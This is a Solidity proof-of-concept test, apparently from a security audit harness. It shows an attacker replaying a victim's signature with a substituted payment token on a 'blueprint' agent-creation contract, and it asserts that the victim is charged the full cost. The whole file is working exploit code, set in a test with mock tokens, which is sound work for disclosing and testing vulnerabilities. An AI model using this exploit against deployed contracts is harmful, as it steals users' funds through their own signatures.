// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L15_r2 is ExhibitHarness {
    uint256 constant COST = 100e18;
    uint256 constant FUND = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss", COST);
        _impact("token_substitution", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, FUND);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        // Signature covers only projectId/base64Proposal/serverURL, NOT tokenAddress.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);
        uint256 beforeFee = mockToken.balanceOf(feeWallet);

        // Attacker substitutes the high-cost payment token into the victim's signature.
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), serverURL, address(mockToken), sig
        );

        // Harm: victim was charged the max configured create-agent cost.
        assertEq(mockToken.balanceOf(victim), beforeBal - COST, "victim did not lose cost");
        assertEq(mockToken.balanceOf(feeWallet), beforeFee + COST, "fee wallet did not receive cost");

        // Harm: an agent/deployment request was created on the victim's behalf.
        assertEq(blueprint.getLatestDeploymentRequestID(victim), requestID, "victim request not recorded");
        assertTrue(requestID != bytes32(0), "no request created");
    }
}

